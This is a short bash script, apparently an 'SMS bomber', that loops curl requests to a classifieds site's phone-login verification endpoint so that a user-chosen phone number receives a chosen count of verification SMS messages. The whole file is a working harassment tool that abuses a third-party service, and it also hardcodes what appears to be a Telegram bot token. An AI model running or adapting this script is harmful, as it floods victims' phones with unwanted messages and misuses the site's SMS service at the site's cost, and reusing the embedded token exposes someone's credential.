#!/bin/bash

TOKEN="7967640685:AAHhh-nf4LEmJCh-JeFfD80iUmHgodtGjaU"
API_URL="https://bikroy.com/data/phone_number_login/verifications/phone_login?phone="

function send_sms {
    local phone_number=$1
    local count=$2
    for ((i=1; i<=count; i++)); do
        curl -s "${API_URL}${phone_number}" > /dev/null
        echo "SMS sent to ${phone_number} - Count: ${i}"
        sleep 1  # Adding a delay to avoid overwhelming the server
    done
}

function start_bot {
    while true; do
        read -p "Enter phone number: " phone_number
        read -p "Enter number of SMS to send: " count
        send_sms "$phone_number" "$count"
    done
}

start_bot
